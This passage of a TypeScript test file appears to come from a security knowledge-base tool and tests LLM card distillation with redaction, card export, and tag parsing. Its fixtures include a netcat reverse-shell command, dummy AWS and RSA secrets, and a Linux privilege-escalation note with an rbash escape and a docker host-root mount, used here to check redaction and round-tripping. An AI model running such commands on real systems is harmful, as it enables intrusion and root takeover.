        commands: ["aws configure set aws_access_key_id AKIAIOSFODNN7EXAMPLE", "nc 10.0.0.9 4444 -e /bin/sh"],
        rawExcerpt: "-----BEGIN RSA PRIVATE KEY-----\nabc\n-----END RSA PRIVATE KEY-----" };
      return Response.json({ type: "message", stop_reason: "end_turn", content: [{ type: "text", text: JSON.stringify({ cards: [card] }) }] });
    },
  });
  const prevKey = process.env.SECKB_LLM_API_KEY;
  process.env.SECKB_LLM_API_KEY = "test-key";
  try {
    const cfg = domainConfig("llm");
    cfg.llm = { baseUrl: `http://127.0.0.1:${mock.port}`, model: "deepseek-v4.1-flash" };
    const doc = scanVault(cfg).find((d) => d.relPath.includes("ssh hardening"))!;
    expect(doc.domain).toBe("blueteam");
    const [c] = await distillDoc(doc, cfg, "llm");
    expect(c.domain).toBe("blueteam");
    expect(["hardening", "detection", "response", "concept"]).toContain(c.phase); // off-domain "privesc" coerced
    const out = JSON.stringify(c);
    expect(out).not.toMatch(/192\.168\.5\.5|172\.16\.0\.4|10\.0\.0\.9|sk-abcdef|AKIAIOSFODNN7EXAMPLE|BEGIN RSA/);
    expect(c.title).toContain("<TARGET_IP>");
    expect(c.triggers[0]).toContain("<TARGET_IP>");
    expect(c.summary).toContain("<REDACTED_SECRET>");
    expect(c.commands[0]).toContain("<REDACTED_SECRET>");
    expect(c.commands[1]).toContain("<ATTACKER_IP>");
    expect(c.rawExcerpt).toBe("<REDACTED_PRIVATE_KEY>");
    const sys: string = seen[0].system;
    expect(sys).toContain("defensive-security");
    expect(sys).toContain("<USER>, <PASS>, <HASH>");
    expect(sys).toContain("commands[] holds ONLY executable command templates");
    expect(sys).toMatch(/hardening\|detection\|response\|concept\.$/);
    rmSync(join(cfg.vaultDir, ".."), { recursive: true, force: true });
  } finally {
    if (prevKey === undefined) delete process.env.SECKB_LLM_API_KEY; else process.env.SECKB_LLM_API_KEY = prevKey;
    mock.stop(true);
  }
});

test("writeCardsTree: <domain>/<phase>/*.md + INDEX.md, public-only isolation, orphan cleanup, wipe guard", async () => {
  const cfg = domainConfig("tree");
  const db = openDb(":memory:", cfg);
  await syncVault(db, cfg, { embedder: stub, mode: "heuristic" }); // also rebuilds <dataDir>/cards (local, all active)
  const files = (dir: string) => [...new Bun.Glob("**/*.md").scanSync({ cwd: dir })].filter((f) => f !== "INDEX.md");
  const local = join(cfg.dataDir, "cards");
  expect(files(local).length).toBe(stats(db, false).cards);
  expect(files(local).some((f) => readFileSync(join(local, f), "utf8").includes('source: "Private/'))).toBe(true);

  const pub = cfg.publish.publicCardsDir;
  const n = writeCardsTree(db, pub, true);
  const pubFiles = files(pub);
  expect(pubFiles.length).toBe(n);
  expect(n).toBe((db.query("SELECT COUNT(*) n FROM cards WHERE visibility = 'public'").get() as any).n);
  for (const f of pubFiles) {
    expect(f).toMatch(/^(redteam|blueteam|compliance)\/[a-z_]+\/[a-z0-9-]+-[0-9a-f]{6}\.md$/);
    const text = readFileSync(join(pub, f), "utf8");
    const [, dom, phase] = f.match(/^(\w+)\/(\w+)\//)!;
    expect(text).toContain(`domain: ${dom}\nphase: ${phase}\nvisibility: public`);
    expect(text).not.toContain("Private/");
    expect(text).not.toContain("rawExcerpt");
    expect(text.split("\n").length).toBeLessThanOrEqual(40);
  }
  expect(pubFiles.some((f) => f.startsWith("blueteam/"))).toBe(true);
  const index = readFileSync(join(pub, "INDEX.md"), "utf8");
  expect(index).toContain("rg -il");
  expect(index.split("\n").filter((l) => /^\| (redteam|blueteam|compliance) \|/.test(l)).length).toBe(n);
  for (const f of pubFiles) expect(index).toContain(`](${f})`);

  // orphan cleanup: a deleted note's card files vanish from both trees on the next rebuild
  rmSync(join(cfg.vaultDir, "Public/blueteam/ssh hardening.md"));
  await syncVault(db, cfg, { embedder: stub, mode: "heuristic" });
  writeCardsTree(db, pub, true);
  for (const dir of [local, pub]) {
    expect(files(dir).some((f) => readFileSync(join(dir, f), "utf8").includes("ssh hardening.md"))).toBe(false);
    expect(readFileSync(join(dir, "INDEX.md"), "utf8")).not.toContain("ssh hardening.md");
  }

  // wipe guard: never rm -rf a non-empty directory that is not a cards tree
  const foreign = join(cfg.dataDir, "notes");
  mkdirSync(foreign, { recursive: true });
  writeFileSync(join(foreign, "keep.md"), "mine");
  expect(() => writeCardsTree(db, foreign, true)).toThrow(/refusing to wipe/);
  expect(existsSync(join(foreign, "keep.md"))).toBe(true);
  db.close();
  rmSync(join(cfg.vaultDir, ".."), { recursive: true, force: true });
});

// ---- round trip: a data/cards/*.md copied into kb/Public/ must re-index as exactly 1 intact card ----
test("writeCardsTree round trip: exported card copied into Public/redteam re-syncs as exactly 1 card", async () => {
  const root = mkdtempSync(join(tmpdir(), "seckb-rt-"));
  const mk = (n: string): Config => ({ ...config, vaultDir: join(root, n, "kb"), dataDir: join(root, n, "data"),
    publish: { publicDbPath: join(root, n, "pub.sqlite"), publicCardsDir: join(root, n, "public-cards") } });
  const a = mk("a");
  mkdirSync(join(a.vaultDir, "Private/redteam"), { recursive: true });
  writeFileSync(join(a.vaultDir, "Private/redteam/raw note.md"), [
    "# rbash escape via ed then docker group privesc",
    "The low-priv user lands in rbash without vi; ed is allowed, so spawn a shell from ed, then abuse docker group membership to mount the host root.",
    "```bash", "ed", "docker run -v /:/mnt --rm -it alpine chroot /mnt sh", "```", "#privesc/linux #privesc/docker",
  ].join("\n"));
  const dbA = openDb(":memory:", a);
  await syncVault(dbA, a, { embedder: stub, mode: "heuristic" }); // writes <dataDir>/cards
  const [orig] = (dbA.query("SELECT body_json FROM cards").all() as { body_json: string }[]).map((r) => JSON.parse(r.body_json));
  dbA.close();
  expect(orig.triggers.length).toBeGreaterThan(0); // exported file will carry both the Triggers and Commands blocks
  expect(orig.commands.length).toBeGreaterThan(0);
  const file = [...new Bun.Glob("**/*.md").scanSync({ cwd: join(a.dataDir, "cards") })].find((f) => f !== "INDEX.md")!;
  const md = readFileSync(join(a.dataDir, "cards", file), "utf8");
  expect(md.split("\n").filter((l) => /^#{1,6}\s/.test(l))).toEqual([`# ${orig.title}`]); // a single heading: nothing for sectionize() to split

  const b = mk("b");
  mkdirSync(join(b.vaultDir, "Public/redteam"), { recursive: true });
  writeFileSync(join(b.vaultDir, "Public/redteam/rbash-ed-escape.md"), md);
  const dbB = openDb(":memory:", b);
  await syncVault(dbB, b, { embedder: stub, mode: "heuristic" });
  const cards = (dbB.query("SELECT body_json FROM cards").all() as { body_json: string }[]).map((r) => JSON.parse(r.body_json));
  expect(cards.length).toBe(1);
  const [c] = cards;
  expect(c.title).toBe(orig.title);
  expect(["Triggers", "Commands"]).not.toContain(c.title);
  expect(c.summary).toBe(orig.summary); // labelled blocks stripped before the summary is built
  expect(c.summary).not.toContain("Triggers");
  expect(c.summary).not.toContain("Commands");
  expect(c.commands).toEqual(orig.commands);
  expect(c.tags.length).toBeGreaterThan(0);
  expect(c.tags).toEqual(orig.tags);         // via frontmatter tags: [...]
  expect(c.triggers.length).toBeGreaterThan(0);
  expect(c.triggers).toEqual(orig.triggers); // via the **Triggers** bullets
  expect([c.domain, c.visibility]).toEqual(["redteam", "public"]);
  dbB.close();
  rmSync(root, { recursive: true, force: true });
});

test("frontmatter tags: JSON/YAML inline array, comma list, Obsidian block list; aliased + merged with body #tags", () => {
  const body = "# Note\nEnough meaningful body text to clear the eighty character quality gate for this note. #body/tag\n```\nsudo id\n```";
  const aliases = { postgre: "service/postgresql", linux_priv_escaltion: "privesc/linux" };
  const tagsOf = (fm: string) => processDoc("/x/n.md", "n.md", `---\n${fm}\n---\n${body}`, { ...config, tagAliases: aliases }).tags;
  expect(tagsOf('tags: ["privesc/linux","privesc/docker"]')).toEqual(["privesc/linux", "privesc/docker", "body/tag"]); // writeCardsTree JSON
  expect(tagsOf("tags: [postgre, '#Recon/SMB', \"x\"]")).toEqual(["service/postgresql", "Recon/SMB", "x", "body/tag"]); // YAML inline, case kept
  expect(tagsOf("tags: linux_priv_escaltion/docker, web")).toEqual(["privesc/linux/docker", "web", "body/tag"]);       // comma list + nested alias
  expect(tagsOf("seckb_domain: blueteam\ntags:\n  - detection/ssh\n  - \"#hardening\"\nother: 1")).toEqual(["detection/ssh", "hardening", "body/tag"]); // block list
  expect(tagsOf("tags: []")).toEqual(["body/tag"]);
  expect(tagsOf("title: no tags here")).toEqual(["body/tag"]);
  expect(tagsOf("tags: [body/tag]")).toEqual(["body/tag"]); // deduped against the body tag
});
